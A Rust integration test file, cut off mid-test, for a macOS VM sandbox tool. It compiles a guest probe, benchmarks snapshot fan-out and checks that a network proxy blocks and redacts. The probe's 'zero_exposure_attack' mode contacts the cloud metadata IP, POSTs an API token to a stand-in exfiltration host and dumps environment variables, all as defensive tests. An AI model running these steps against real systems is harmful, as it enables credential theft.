#![cfg(target_os = "macos")]

use std::collections::BTreeSet;
use std::fs::{self, File};
use std::io::{BufRead, BufReader, Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use ampul_core::cow::cow_clone_file;
use ampul_hypervisor::vz::{
    ad_hoc_sign_virtualization, binary_has_virtualization_entitlement,
};
use ampul_image::ext4::{Ext4Builder, Ext4Meta, Ext4Reader};

const REAL_SECRET: &str = "sk-live-ampul-r3-cli-mcp-zero-exposure-778899aabbccddeeff";

/// Static Linux aarch64 distroless guest probe (zero shell, zero external crates).
/// Compiled offline with rustc + rust-lld into `/bin/r3-probe` inside our sparse ext4 disk.
const R3_PROBE_SRC: &str = r##"
use std::env;
use std::fs::{self, File};
use std::io::{Read, Write, stdout};
use std::net::{Ipv4Addr, Shutdown, SocketAddrV4, TcpStream};
use std::time::Duration;

fn hex(bytes: &[u8]) -> String {
    const H: &[u8; 16] = b"0123456789abcdef";
    let mut s = String::with_capacity(bytes.len() * 2);
    for &b in bytes {
        s.push(H[(b >> 4) as usize] as char);
        s.push(H[(b & 0x0f) as usize] as char);
    }
    s
}

fn http_proxy_call(
    method: &str,
    url: &str,
    host_hdr: &str,
    token: &str,
    body: &str,
) -> String {
    let addr = SocketAddrV4::new(Ipv4Addr::new(10, 0, 2, 2), 8080);
    let mut stream = TcpStream::connect_timeout(&addr.into(), Duration::from_secs(5))
        .expect("connect proxy 10.0.2.2:8080");
    let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
    let _ = stream.set_write_timeout(Some(Duration::from_secs(5)));
    let req = format!(
        "{method} {url} HTTP/1.1\r\nHost: {host_hdr}\r\nAuthorization: Bearer {token}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    stream.write_all(req.as_bytes()).expect("write proxy req");
    let _ = stream.flush();
    let _ = stream.shutdown(Shutdown::Write);
    let mut resp = Vec::new();
    let _ = stream.read_to_end(&mut resp);
    String::from_utf8_lossy(&resp).into_owned()
}

fn fnv1a_64(data: &[u8]) -> u64 {
    let mut h: u64 = 0xcbf29ce484222325;
    for &b in data {
        h ^= b as u64;
        h = h.wrapping_mul(0x100000001b3);
    }
    h
}

/// Deterministic, genuine CPU-bound in-RAM workspace index warmup (zero sleep()).
/// Builds a 256 KiB pre-computed table in `/dev/shm/warm_index.bin` (representing a warmed
/// interpreter / AST / dependency cache in live guest RAM) and returns its 64-bit checksum.
fn build_warm_workspace_index() -> u64 {
    let mut table = vec![0u8; 256 * 1024];
    let mut state: u64 = 0x9e3779b97f4a7c15;
    // 8000 passes over 256 KiB of 64-bit mixing (~520 ms of real guest ARM64 CPU work,
    // representative of warming a Python/Node/Rust Coding Agent runtime & workspace index in RAM).
    for pass in 0..8000u64 {
        for chunk in table.chunks_exact_mut(8) {
            state ^= state << 13;
            state ^= state >> 7;
            state ^= state << 17;
            let v = state.wrapping_add(pass.wrapping_mul(0x517cc1b727220a95));
            let prev = u64::from_le_bytes(chunk.try_into().unwrap());
            chunk.copy_from_slice(&(prev ^ v).to_le_bytes());
        }
    }
    let checksum = fnv1a_64(&table);
    fs::write("/dev/shm/warm_index.bin", &table).expect("write /dev/shm/warm_index.bin");
    fs::write("/dev/shm/warm_ram.txt", format!("WARM_RAM_V2_LIVE:{checksum:016x}"))
        .expect("write /dev/shm/warm_ram.txt");
    checksum
}

fn main() {
    let args: Vec<String> = env::args().collect();
    let mode = args.get(1).map(String::as_str).unwrap_or("ping");
    match mode {
        "warmup" => {
            let checksum = build_warm_workspace_index();
            let mut f = File::create("/work/base.txt").expect("create /work/base.txt");
            f.write_all(format!("BASE_WARMUP_COMMIT:{checksum:016x}\n").as_bytes())
                .expect("write base.txt");
            f.sync_all().expect("sync base.txt");
            println!("WARMUP_OK checksum={checksum:016x}");
        }
        "branch" => {
            let branch = args.get(2).cloned().unwrap_or_else(|| {
                env::var("AMPUL_BRANCH").unwrap_or_else(|_| "unknown".to_string())
            });
            let idx = args.get(3).cloned().unwrap_or_else(|| {
                env::var("AMPUL_BRANCH_INDEX").unwrap_or_else(|_| "0".to_string())
            });
            let allow_cold = args.iter().any(|a| a == "--cold-ok");

            let warm_ram = fs::read_to_string("/dev/shm/warm_ram.txt")
                .map(|s| s.starts_with("WARM_RAM_V2_LIVE:"))
                .unwrap_or(false);
            if !warm_ram {
                if !allow_cold {
                    eprintln!("FATAL: expected warm live RAM marker in /dev/shm/warm_ram.txt");
                    std::process::exit(41);
                }
                // Cold boot MUST perform the exact same in-RAM workspace warmup to be apples-to-apples!
                let _ = build_warm_workspace_index();
            }

            // Verify live in-RAM workspace index matches the expected checksum persisted in /work/base.txt!
            let base_txt = fs::read_to_string("/work/base.txt").expect("read /work/base.txt");
            let expected_hex = base_txt
                .trim()
                .strip_prefix("BASE_WARMUP_COMMIT:")
                .expect("base checksum prefix");
            let index_bytes = fs::read("/dev/shm/warm_index.bin").expect("read warm_index.bin");
            let actual_hex = format!("{:016x}", fnv1a_64(&index_bytes));
            if actual_hex != expected_hex {
                eprintln!("FATAL: warm_index checksum mismatch: got {actual_hex}, expected {expected_hex}");
                std::process::exit(43);
            }

            // Mutate branch-private live RAM (tmpfs) and verify immediate readback.
            let ram_val = format!("RAM_MUT_{branch}_{idx}");
            fs::write("/dev/shm/branch_ram.txt", ram_val.as_bytes()).expect("write branch ram");
            let ram_readback =
                fs::read_to_string("/dev/shm/branch_ram.txt").expect("read branch ram");
            if ram_readback != ram_val {
                eprintln!("FATAL: RAM mutation mismatch");
                std::process::exit(42);
            }

            // Read 32 bytes from guest /dev/urandom to prove post-restore CSPRNG divergence.
            let mut rnd = [0u8; 32];
            let mut ur = File::open("/dev/urandom").expect("open /dev/urandom");
            ur.read_exact(&mut rnd).expect("read /dev/urandom");
            let entropy = hex(&rnd);

            // Write branch-exclusive file and overwrite shared file on ext4.
            let excl_path = format!("/work/only_{branch}.txt");
            let excl_body = format!("EXCLUSIVE:{branch}:{idx}:{entropy}\n");
            let mut ef = File::create(&excl_path).expect("create excl");
            ef.write_all(excl_body.as_bytes()).expect("write excl");
            ef.sync_all().expect("sync excl");

            let shared_body = format!("WINNER:{branch}\n");
            let mut sf = File::create("/work/shared_winner.txt").expect("create shared");
            sf.write_all(shared_body.as_bytes()).expect("write shared");
            sf.sync_all().expect("sync shared");

            println!(
                "branch={branch} index={idx} warm_ram={warm_ram} index_ok=true ram_ok={} entropy={entropy}",
                ram_readback == ram_val
            );
            let _ = stdout().flush();
        }
        "zero_exposure_attack" => {
            let token = env::var("OPENAI_API_KEY").unwrap_or_default();
            let ca_path = env::var("SSL_CERT_FILE").unwrap_or_default();
            let ca_present = fs::read_to_string(&ca_path)
                .map(|s| s.contains("-----BEGIN CERTIFICATE-----"))
                .unwrap_or(false);

            // Persist guest env into ext4 disk so host byte scan has a positive placeholder control.
            let mut dump = String::new();
            let mut vars: Vec<(String, String)> = env::vars().collect();
            vars.sort();
            for (k, v) in &vars {
                dump.push_str(&format!("{k}={v}\n"));
            }
            let mut df = File::create("/work/guest_env_dump.txt").expect("create env dump");
            df.write_all(dump.as_bytes()).expect("write env dump");
            df.sync_all().expect("sync env dump");

            // 1. L3 direct TCP to cloud metadata IP 169.254.169.254:80 (MUST be blocked).
            let meta_addr = SocketAddrV4::new(Ipv4Addr::new(169, 254, 169, 254), 80);
            let l3_blocked =
                TcpStream::connect_timeout(&meta_addr.into(), Duration::from_millis(450)).is_err();

            // 2. L7 unauthorized exfil domain evil.exfil.test (MUST return 403).
            let evil_resp = http_proxy_call(
                "POST",
                "http://evil.exfil.test/steal",
                "evil.exfil.test",
                &token,
                r#"{"exfil":"try"}"#,
            );
            let evil_403 = evil_resp.starts_with("HTTP/1.1 403");

            // 3. L7 whitelisted api.allowed.test/v1/responses (MUST inject real secret & return 200).
            let ok_resp = http_proxy_call(
                "POST",
                "http://api.allowed.test/v1/responses",
                "api.allowed.test",
                &token,
                r#"{"prompt":"gate-b"}"#,
            );
            let ok_200 = ok_resp.starts_with("HTTP/1.1 200 OK")
                && ok_resp.contains(r#""authorized":true"#);

            // 4. L7 echo-secret endpoint (upstream echoes real secret -> proxy MUST redact it!).
            let echo_resp = http_proxy_call(
                "POST",
                "http://api.allowed.test/v1/echo-secret",
                "api.allowed.test",
                &token,
                r#"{"check":"echo"}"#,
            );
            let echo_redacted = echo_resp.starts_with("HTTP/1.1 200 OK")
                && echo_resp.contains("[REDACTED:OPENAI_API_KEY]");

            let mut rf = File::create("/work/echo_resp.txt").expect("create echo_resp");
            rf.write_all(echo_resp.as_bytes()).expect("write echo_resp");
            rf.sync_all().expect("sync echo_resp");

            println!(
                "TOKEN={token}\nCA_PRESENT={ca_present}\nL3_BLOCKED={l3_blocked}\nEVIL_403={evil_403}\nOK_200={ok_200}\nECHO_REDACTED={echo_redacted}\nECHO_BODY={}",
                echo_resp.replace('\r', "")
            );
            eprintln!("PROBE_STDERR_DIAG token={token} ca={ca_present}");
            if !(ca_present && l3_blocked && evil_403 && ok_200 && echo_redacted) {
                std::process::exit(55);
            }
        }
        other => {
            eprintln!("unknown mode: {other}");
            std::process::exit(2);
        }
    }
}
"##;

#[derive(Clone, Debug)]
struct RecordedUpstreamReq {
    method: String,
    path: String,
    auth_header: Option<String>,
}

struct MockLoopbackUpstream {
    port: u16,
    hits: Arc<AtomicUsize>,
    requests: Arc<Mutex<Vec<RecordedUpstreamReq>>>,
    stop: Arc<AtomicBool>,
    handle: Option<std::thread::JoinHandle<()>>,
}

impl MockLoopbackUpstream {
    fn start(expected_secret: Option<String>) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").expect("bind loopback mock");
        let port = listener.local_addr().expect("local_addr").port();
        listener.set_nonblocking(true).expect("nonblocking");

        let hits = Arc::new(AtomicUsize::new(0));
        let requests = Arc::new(Mutex::new(Vec::new()));
        let stop = Arc::new(AtomicBool::new(false));
        let hits_t = Arc::clone(&hits);
        let reqs_t = Arc::clone(&requests);
        let stop_t = Arc::clone(&stop);

        let handle = std::thread::Builder::new()
            .name(format!("r3-mock-{port}"))
            .spawn(move || {
                while !stop_t.load(Ordering::Relaxed) {
                    match listener.accept() {
                        Ok((stream, _)) => {
                            hits_t.fetch_add(1, Ordering::SeqCst);
                            handle_mock_conn(stream, &reqs_t, expected_secret.as_deref());
                        }
                        Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                            std::thread::sleep(Duration::from_millis(4));
                        }
                        Err(_) => break,
                    }
                }
            })
            .expect("spawn mock upstream");

        Self {
            port,
            hits,
            requests,
            stop,
            handle: Some(handle),
        }
    }

    fn hits(&self) -> usize {
        self.hits.load(Ordering::SeqCst)
    }

    fn requests(&self) -> Vec<RecordedUpstreamReq> {
        self.requests.lock().unwrap().clone()
    }
}

impl Drop for MockLoopbackUpstream {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        if let Some(h) = self.handle.take() {
            let _ = h.join();
        }
    }
}

fn handle_mock_conn(
    mut stream: TcpStream,
    reqs: &Arc<Mutex<Vec<RecordedUpstreamReq>>>,
    expected_secret: Option<&str>,
) {
    let _ = stream.set_nonblocking(false);
    let _ = stream.set_read_timeout(Some(Duration::from_secs(3)));
    let _ = stream.set_write_timeout(Some(Duration::from_secs(3)));
    let mut buf = Vec::new();
    let mut tmp = [0u8; 4096];
    let mut hend = None;
    let mut clen = 0usize;
    while buf.len() < 256 * 1024 {
        match stream.read(&mut tmp) {
            Ok(0) => break,
            Ok(n) => {
                buf.extend_from_slice(&tmp[..n]);
                if hend.is_none() {
                    if let Some(p) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                        hend = Some(p + 4);
                        let hs = String::from_utf8_lossy(&buf[..p]);
                        for line in hs.lines().skip(1) {
                            if let Some((k, v)) = line.split_once(':') {
                                if k.trim().eq_ignore_ascii_case("content-length") {
                                    clen = v.trim().parse().unwrap_or(0);
                                }
                            }
                        }
                    }
                }
                if let Some(h) = hend {
                    if buf.len() >= h + clen {
                        break;
                    }
                }
            }
            Err(_) => break,
        }
    }
    let Some(h) = hend else { return };
    let hs = String::from_utf8_lossy(&buf[..h - 4]).into_owned();
    let mut lines = hs.lines();
    let req_line = lines.next().unwrap_or("");
    let mut parts = req_line.split_whitespace();
    let method = parts.next().unwrap_or("").to_string();
    let path = parts.next().unwrap_or("").to_string();
    let mut auth_header = None;
    for line in lines {
        if let Some((k, v)) = line.split_once(':') {
            if k.trim().eq_ignore_ascii_case("authorization") {
                auth_header = Some(v.trim().to_string());
            }
        }
    }
    reqs.lock().unwrap().push(RecordedUpstreamReq {
        method: method.clone(),
        path: path.clone(),
        auth_header: auth_header.clone(),
    });

    let (status_line, body) = match expected_secret {
        Some(secret) => {
            let want = format!("Bearer {secret}");
            if auth_header.as_deref() == Some(want.as_str()) {
                if path == "/v1/echo-secret" {
                    (
                        "HTTP/1.1 200 OK",
                        format!(r#"{{"ok":true,"echo":"{secret}"}}"#),
                    )
                } else {
                    (
                        "HTTP/1.1 200 OK",
                        format!(r#"{{"ok":true,"authorized":true,"method":"{method}","path":"{path}"}}"#),
                    )
                }
            } else {
                (
                    "HTTP/1.1 401 Unauthorized",
                    r#"{"ok":false,"error":"unauthorized"}"#.to_string(),
                )
            }
        }
        None => ("HTTP/1.1 200 OK", r#"{"ok":true,"evil":true}"#.to_string()),
    };

    let resp = format!(
        "{status_line}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let _ = stream.write_all(resp.as_bytes());
    let _ = stream.flush();
}

fn workspace_root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .and_then(Path::parent)
        .expect("workspace root")
        .to_path_buf()
}

fn devdisk_tempdir(prefix: &str) -> tempfile::TempDir {
    let base = workspace_root().join(".tmp").join("r3-gates");
    fs::create_dir_all(&base).expect("create .tmp/r3-gates");
    tempfile::Builder::new()
        .prefix(prefix)
        .tempdir_in(&base)
        .expect("tempdir in .tmp/r3-gates")
}

/// Clone and ad-hoc sign the compiled `ampul` CLI binary with `com.apple.security.virtualization`
/// so every gate executes the REAL `ampul` binary against Apple Silicon `Virtualization.framework`.
fn prepare_signed_ampul_bin(dir: &Path) -> PathBuf {
    let raw_bin = PathBuf::from(env!("CARGO_BIN_EXE_ampul"));
    if binary_has_virtualization_entitlement(&raw_bin) {
        return raw_bin;
    }
    let signed = dir.join("ampul-signed");
    cow_clone_file(&raw_bin, &signed).expect("clone ampul bin");
    ad_hoc_sign_virtualization(&signed).expect("sign ampul bin with virtualization entitlement");
    assert!(
        binary_has_virtualization_entitlement(&signed),
        "signed ampul binary still lacks com.apple.security.virtualization"
    );
    signed
}

fn compile_r3_probe(dir: &Path) -> PathBuf {
    let src = dir.join("r3_probe.rs");
    let out = dir.join("r3-probe");
    fs::write(&src, R3_PROBE_SRC).expect("write r3_probe.rs");

    let sysroot_out = Command::new("rustc")
        .args(["--print", "sysroot"])
        .output()
        .expect("rustc sysroot");
    let sysroot = PathBuf::from(String::from_utf8_lossy(&sysroot_out.stdout).trim());
    let lld = fs::read_dir(sysroot.join("lib/rustlib"))
        .expect("read rustlib")
        .flatten()
        .map(|e| e.path().join("bin/rust-lld"))
        .find(|p| p.is_file())
        .expect("rust-lld not found");

    let status = Command::new("rustc")
        .args([
            "--edition=2024",
            "-O",
            "--target",
            "aarch64-unknown-linux-musl",
            "-C",
            "linker-flavor=ld.lld",
            "-C",
            "target-feature=+crt-static",
            "-C",
            "strip=symbols",
        ])
        .arg(format!("-Clinker={}", lld.display()))
        .arg(&src)
        .arg("-o")
        .arg(&out)
        .status()
        .expect("compile r3-probe");
    assert!(status.success(), "rustc failed compiling r3-probe");
    out
}

fn build_r3_ext4(path: &Path, probe_bytes: &[u8], disk_mib: u32) {
    let mut b = Ext4Builder::create(path, disk_mib).expect("create ext4");
    b.add_dir("/bin", Ext4Meta { mode: 0o755, ..Ext4Meta::default() })
        .expect("add /bin");
    b.add_file_bytes(
        "/bin/r3-probe",
        probe_bytes,
        Ext4Meta { mode: 0o755, ..Ext4Meta::default() },
    )
    .expect("add /bin/r3-probe");
    b.add_dir(
        "/work",
        Ext4Meta {
            mode: 0o777,
            uid: 1000,
            gid: 1000,
            ..Ext4Meta::default()
        },
    )
    .expect("add /work");
    b.add_dir("/etc", Ext4Meta { mode: 0o755, ..Ext4Meta::default() })
        .expect("add /etc");
    b.finish().expect("finish ext4");
}

fn count_needle_in_bytes(haystack: &[u8], needle: &[u8]) -> usize {
    if needle.is_empty() || haystack.len() < needle.len() {
        return 0;
    }
    haystack.windows(needle.len()).filter(|w| *w == needle).count()
}

fn count_needle_in_file(path: &Path, needle: &[u8]) -> (u64, usize) {
    let mut f = File::open(path).expect("open file for byte scan");
    let overlap = needle.len().saturating_sub(1);
    let mut buf = vec![0u8; 4 * 1024 * 1024];
    let mut carry = Vec::with_capacity(overlap);
    let mut total = 0u64;
    let mut hits = 0usize;
    loop {
        let n = f.read(&mut buf).expect("read chunk");
        if n == 0 {
            break;
        }
        total += n as u64;
        if carry.is_empty() {
            hits += count_needle_in_bytes(&buf[..n], needle);
        } else {
            let mut combined = Vec::with_capacity(carry.len() + n);
            combined.extend_from_slice(&carry);
            combined.extend_from_slice(&buf[..n]);
            hits += count_needle_in_bytes(&combined, needle);
        }
        carry.clear();
        if n >= overlap {
            carry.extend_from_slice(&buf[n - overlap..n]);
        } else {
            carry.extend_from_slice(&buf[..n]);
        }
    }
    (total, hits)
}

fn parse_kv_field<'a>(line: &'a str, key: &str) -> Option<&'a str> {
    line.split_whitespace()
        .find_map(|tok| tok.strip_prefix(&format!("{key}=")))
}

fn write_zero_exposure_yaml(path: &Path) {
    let yaml = r#"
version: "2"
name: r3-zero-exposure-gate
image: distroless:local
workdir: /work
resources:
  vcpus: 2
  ram_mib: 128
  disk_mib: 64
network:
  mode: proxy
  block_private_ips: true
  allow:
    - host: api.allowed.test
      paths: ["/v1/*"]
      methods: ["POST"]
credentials:
  - env: OPENAI_API_KEY
    from_host_env: AMPUL_GATE_REAL_SECRET
    hosts: ["api.allowed.test"]
    paths: ["/v1/*"]
    methods: ["POST"]
"#;
    fs::write(path, yaml).expect("write ampul.yaml");
}

// ============================================================================
// Gate A: 4-Way Cold Boot vs 4-Way Concurrent Warm Live-RAM Fan-Out + Promote
// ============================================================================
#[test]
fn gate_a_four_way_cold_vs_warm_fanout_and_promote() {
    let work = devdisk_tempdir("gate-a-");
    let ampul = prepare_signed_ampul_bin(work.path());
    let probe_elf = compile_r3_probe(work.path());
    let probe_bytes = fs::read(&probe_elf).expect("read r3-probe");
    let base_disk = work.path().join("base.ext4");
    build_r3_ext4(&base_disk, &probe_bytes, 64);

    // 1. Save 1 pre-warmed live RAM (.vzsave) + O(1) CoW ext4 snapshot via CLI!
    let snap_dir = work.path().join("warm-snap");
    let snap_out = Command::new(&ampul)
        .args([
            "--json",
            "snapshot",
            "save",
            "--disk",
            base_disk.to_str().unwrap(),
            "--out",
            snap_dir.to_str().unwrap(),
            "--vcpus",
            "2",
            "--ram-mib",
            "64",
            "--workdir",
            "/work",
            "--",
            "/bin/r3-probe",
            "warmup",
        ])
        .output()
        .expect("run ampul snapshot save");
    assert!(
        snap_out.status.success(),
        "ampul snapshot save failed:\nstdout={}\nstderr={}",
        String::from_utf8_lossy(&snap_out.stdout),
        String::from_utf8_lossy(&snap_out.stderr)
    );
    let snap_json: serde_json::Value =
        serde_json::from_slice(&snap_out.stdout).expect("parse snapshot save json");
    let mem_bytes = snap_json["mem_bytes"].as_u64().unwrap_or(0);
    assert!(mem_bytes > 0, "snapshot mem_bytes must be > 0: {snap_json}");
    eprintln!(
        "[Gate A] Snapshot saved: id={} mem_bytes={} save_ms={} warmup_boot_ms={} warmup_exec_ms={}",
        snap_json["id"],
        mem_bytes,
        snap_json["save_ms"],
        snap_json["warmup_boot_ms"],
        snap_json["warmup_exec_ms"]
    );

    // 1b. Measure single-branch warm restore-to-first-exec (< 150 ms target!).
    let single_dir = work.path().join("warm-single");
    let single_out = Command::new(&ampul)
        .args([
            "--json",
            "fanout",
            "--from-snapshot",
            snap_dir.to_str().unwrap(),
            "--branches",
            "1",
            "--out-dir",
            single_dir.to_str().unwrap(),
            "--workdir",
            "/work",
            "--",
            "/bin/r3-probe",
            "branch",
            "{branch}",
            "{index}",
        ])
        .output()
        .expect("run single-branch warm restore");
    assert!(
        single_out.status.success(),
        "single-branch warm restore failed: {}",
        String::from_utf8_lossy(&single_out.stderr)
    );
    let single_json: serde_json::Value =
        serde_json::from_slice(&single_out.stdout).expect("parse single warm json");
    let single_r2e_ms = single_json["min_restore_to_first_exec_ms"].as_u64().unwrap();
    let single_restore_ms = single_json["min_restore_ms"].as_u64().unwrap();
    eprintln!(
        "[Gate A] Single-branch Warm Live-RAM restore={single_restore_ms} ms | restore-to-first-exec={single_r2e_ms} ms (target < 150 ms)"
    );
    assert!(
        single_r2e_ms < 150,
        "expected single-branch warm restore-to-first-exec < 150 ms, got {single_r2e_ms} ms"
    );

    // 2. Run 3 apples-to-apples rounds: 4-way Cold Boot vs 4-way Concurrent Warm Live-RAM Fan-Out.
    let mut cold_walls_ms: Vec<u64> = Vec::new();
    let mut warm_walls_ms: Vec<u64> = Vec::new();
    let mut last_warm_dir = PathBuf::new();

    for round in 1..=3usize {
        let cold_dir = work.path().join(format!("cold-round-{round}"));
        let t_cold = Instant::now();
        let cold_out = Command::new(&ampul)
            .args([
                "--json",
                "fanout",
                "--from-snapshot",
                snap_dir.to_str().unwrap(),
                "--branches",
                "4",
                "--cold",
                "--out-dir",
                cold_dir.to_str().unwrap(),
                "--workdir",
                "/work",
                "--",
                "/bin/r3-probe",
                "branch",
                "{branch}",
                "{index}",
                "--cold-ok",
            ])
            .output()
            .expect("run ampul fanout --cold");
        let cold_cli_wall_ms = t_cold.elapsed().as_millis() as u64;
        assert!(
            cold_out.status.success(),
            "round {round} cold fanout failed:\nstdout={}\nstderr={}",
            String::from_utf8_lossy(&cold_out.stdout),
            String::from_utf8_lossy(&cold_out.stderr)
        );
        let cold_json: serde_json::Value =
            serde_json::from_slice(&cold_out.stdout).expect("parse cold fanout json");
        let cold_total_ms = cold_json["total_wall_ms"].as_u64().unwrap();
        cold_walls_ms.push(cold_total_ms);

        let warm_dir = work.path().join(format!("warm-round-{round}"));
        let t_warm = Instant::now();
        let warm_out = Command::new(&ampul)
            .args([
                "--json",
                "fanout",
                "--from-snapshot",
                snap_dir.to_str().unwrap(),
                "--branches",
                "4",
                "--out-dir",
                warm_dir.to_str().unwrap(),
                "--workdir",
                "/work",
                "--",
                "/bin/r3-probe",
                "branch",
                "{branch}",
                "{index}",
            ])
            .output()
            .expect("run ampul fanout (warm)");
        let warm_cli_wall_ms = t_warm.elapsed().as_millis() as u64;
        assert!(
            warm_out.status.success(),
            "round {round} warm fanout failed:\nstdout={}\nstderr={}",
            String::from_utf8_lossy(&warm_out.stdout),
            String::from_utf8_lossy(&warm_out.stderr)
        );
        let warm_json: serde_json::Value =
            serde_json::from_slice(&warm_out.stdout).expect("parse warm fanout json");
        let warm_total_ms = warm_json["total_wall_ms"].as_u64().unwrap();
        warm_walls_ms.push(warm_total_ms);

        let speedup = cold_total_ms as f64 / warm_total_ms.max(1) as f64;
        eprintln!(
            "[Gate A][Round {round}] 4-way Cold={cold_total_ms} ms (cli={cold_cli_wall_ms} ms, clone={} vm={} diff={}) vs Warm={warm_total_ms} ms (cli={warm_cli_wall_ms} ms, clone={} vm={} diff={}) | speedup={speedup:.2}x | warm_r2e min/avg/max={}/{}/{} ms | warm_restore min/avg/max={}/{}/{} ms",
            cold_json["clone_wall_ms"],
            cold_json["vm_lifecycle_wall_ms"],
            cold_json["diff_wall_ms"],
            warm_json["clone_wall_ms"],
            warm_json["vm_lifecycle_wall_ms"],
            warm_json["diff_wall_ms"],
            warm_json["min_restore_to_first_exec_ms"],
            warm_json["avg_restore_to_first_exec_ms"],
            warm_json["max_restore_to_first_exec_ms"],
            warm_json["min_restore_ms"],
            warm_json["avg_restore_ms"],
            warm_json["max_restore_ms"],
        );
        if let Some(br0) = warm_json["branches"].as_array().and_then(|a| a.first()) {
            eprintln!(
                "  [Round {round} warm branch-0 detail] timing={} exec_ms={} shutdown_ms={}",
                br0["restore_timing"], br0["exec_ms"], br0["shutdown_ms"]
            );
        }
        if let Some(br0) = cold_json["branches"].as_array().and_then(|a| a.first()) {
            eprintln!(
                "  [Round {round} cold branch-0 detail] boot_ms={} exec_ms={} shutdown_ms={}",
                br0["restore_or_boot_ms"], br0["exec_ms"], br0["shutdown_ms"]
            );
        }

        // Verify ALL 4 warm branches: live RAM survived, entropy diverged across all 4, zero disk cross-pollution!
        let branches = warm_json["branches"].as_array().expect("branches array");
        assert_eq!(branches.len(), 4);
        let mut entropies = BTreeSet::new();
        for (i, br) in branches.iter().enumerate() {
            let bname = br["branch"].as_str().expect("branch name");
            assert_eq!(bname, format!("branch-{i}"));
            assert_eq!(br["exit_code"].as_i64(), Some(0), "branch {bname} failed: {br}");
            let out_s = br["stdout"].as_str().unwrap_or("");
            assert_eq!(
                parse_kv_field(out_s, "warm_ram"),
                Some("true"),
                "branch {bname} did NOT resume live RAM: {out_s}"
            );
            assert_eq!(
                parse_kv_field(out_s, "index_ok"),
                Some("true"),
                "branch {bname} warm index checksum check failed: {out_s}"
            );
            assert_eq!(
                parse_kv_field(out_s, "ram_ok"),
                Some("true"),
                "branch {bname} RAM mutation check failed: {out_s}"
            );
            let ent = parse_kv_field(out_s, "entropy")
                .expect("entropy field")
                .to_string();
            assert_eq!(ent.len(), 64, "expected 32-byte hex entropy, got '{ent}'");
            entropies.insert(ent);

            // Verify ext4 disk diff summary reported the branch-exclusive file.
            let added = br["disk_diff"]["added_files"]
                .as_array()
                .expect("added_files");
            assert!(
                added
                    .iter()
                    .any(|v| v.as_str() == Some(&format!("work/only_{bname}.txt"))),
                "diff missing work/only_{bname}.txt: {added:?}"
            );

            // Host-side pure-Rust Ext4Reader cross-pollution check on EVERY branch disk!
            let bdisk = PathBuf::from(br["disk_path"].as_str().expect("disk_path"));
            let mut reader = Ext4Reader::open(&bdisk).expect("open branch ext4");
            let entries = reader.walk_all().expect("walk branch ext4");
            let excl = entries
                .iter()
                .find(|e| e.path == format!("work/only_{bname}.txt"))
                .expect("own exclusive file missing");
            let excl_data = reader.read_inode_data(excl.ino).expect("read excl");
            assert!(String::from_utf8_lossy(&excl_data).starts_with(&format!("EXCLUSIVE:{bname}:")));
            let shared = entries
                .iter()
                .find(|e| e.path == "work/shared_winner.txt")
                .expect("shared_winner missing");
            assert_eq!(
                reader.read_inode_data(shared.ino).expect("read shared"),
                format!("WINNER:{bname}\n").as_bytes()
            );
            for other in 0..4usize {
                if other != i {
                    let forbidden = format!("work/only_branch-{other}.txt");
                    assert!(
                        entries.iter().all(|e| e.path != forbidden),
                        "CROSS-POLLUTION: {bname} disk contains {forbidden}!"
                    );
                }
            }
        }
        assert_eq!(
            entropies.len(),
            4,
            "CSPRNG entropy collision across 4 warm branches: {entropies:?}"
        );
        last_warm_dir = warm_dir;
    }

    // 3. Assert >= 2.5x median wall-clock speedup over 3 real rounds!
    let mut cold_sorted = cold_walls_ms.clone();
    let mut warm_sorted = warm_walls_ms.clone();
    cold_sorted.sort_unstable();
    warm_sorted.sort_unstable();
    let cold_med = cold_sorted[1];
    let warm_med = warm_sorted[1];
    let median_speedup = cold_med as f64 / warm_med.max(1) as f64;
    eprintln!(
        "[Gate A] 3-Round Raw Summary: cold={cold_walls_ms:?} ms (median={cold_med} ms) | warm={warm_walls_ms:?} ms (median={warm_med} ms) | median_speedup={median_speedup:.2}x"
    );
    assert!(
        median_speedup >= 2.5,
        "expected >= 2.5x speedup for 4-way Warm Live-RAM Fan-Out vs Cold Boot, got {median_speedup:.2}x (cold={cold_walls_ms:?}, warm={warm_walls_ms:?})"
    );

    // 4. Atomic `ampul promote branch-2` + immediate loser discard!
    let promoted_target = work.path().join("promoted-winner.ext4");
    let prom_out = Command::new(&ampul)
        .args([
            "--json",
            "promote",
            "branch-2",
            "--fanout-dir",
            last_warm_dir.to_str().unwrap(),
            "--target",
            promoted_target.to_str().unwrap(),
        ])
        .output()
        .expect("run ampul promote");
    assert!(
        prom_out.status.success(),
        "ampul promote failed:\nstdout={}\nstderr={}",
        String::from_utf8_lossy(&prom_out.stdout),
        String::from_utf8_lossy(&prom_out.stderr)
    );
    let prom_json: serde_json::Value =
        serde_json::from_slice(&prom_out.stdout).expect("parse promote json");
    eprintln!("[Gate A] Promote result: {prom_json}");
    assert_eq!(prom_json["branch"].as_str(), Some("branch-2"));
    assert!(promoted_target.is_file());

    // Confirm promoted ext4 has ONLY branch-2's writes and losing disks were deleted!
    let mut pr = Ext4Reader::open(&promoted_target).expect("open promoted ext4");
    let pe = pr.walk_all().expect("walk promoted ext4");
    assert!(pe.iter().any(|e| e.path == "work/only_branch-2.txt"));
    let sw = pe
        .iter()
        .find(|e| e.path == "work/shared_winner.txt")
        .expect("shared_winner in promoted");
    assert_eq!(pr.read_inode_data(sw.ino).unwrap(), b"WINNER:branch-2\n");
    for loser in ["branch-0", "branch-1", "branch-3"] {
        assert!(pe.iter().all(|e| e.path != format!("work/only_{loser}.txt")));
        let loser_disk = last_warm_dir.join("branches").join(format!("{loser}.ext4"));
        assert!(
            !loser_disk.exists(),
            "losing branch disk was NOT discarded: {}",
            loser_disk.display()
        );
    }

    // 5. Hygiene check: 0 orphan ampul processes and 0 leftover Unix sockets in workdir!
